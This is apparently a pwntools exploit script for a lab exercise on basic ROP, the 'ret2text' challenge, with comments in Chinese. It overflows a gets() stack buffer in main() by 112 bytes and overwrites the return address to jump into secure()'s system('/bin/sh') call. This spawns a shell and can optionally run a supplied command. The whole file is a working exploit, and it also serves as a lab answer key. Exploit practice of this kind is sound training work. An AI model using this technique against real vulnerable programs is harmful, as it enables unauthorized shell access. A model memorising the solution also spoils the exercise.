#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2text  (实验 2A 基础 ROP 第 1 题)

防护: NX enabled, 无 canary, 无 PIE。
漏洞: main() 中 gets() 栈溢出。
利用: 覆盖 main() 返回地址, 直接跳转到 secure() 里 "system('/bin/sh')"
      对应的代码片段 (push "/bin/sh" ; call system), 从而绕过随机数比较获得 shell。

用法:
    python3 exp.py          # 交互式 shell
    python3 exp.py "id"     # 拿到 shell 后执行 id 并打印输出(自动化验证用)
"""
from pwn import *
import sys

context.log_level = 'error'
context.arch = 'i386'

# 官方提供的二进制 ret2text 中的关键地址 (checksec: NX, no canary, no PIE)
system_binsh = 0x804863a   # secure() 内 "mov [esp], 0x8048763(''/bin/sh''); call system@plt"
offset = 0x6c + 4          # 112 = ebp - buf + 4, 即缓冲区到返回地址的距离

sh = process('./ret2text')
payload = b'A' * offset + p32(system_binsh)
sh.sendline(payload)

if len(sys.argv) > 1:
    sh.sendline(sys.argv[1].encode())
    sh.sendline(b'echo __PWN_DONE__')
    print(sh.recvuntil(b'__PWN_DONE__', timeout=10).decode('latin-1', 'ignore'))
else:
    sh.interactive()
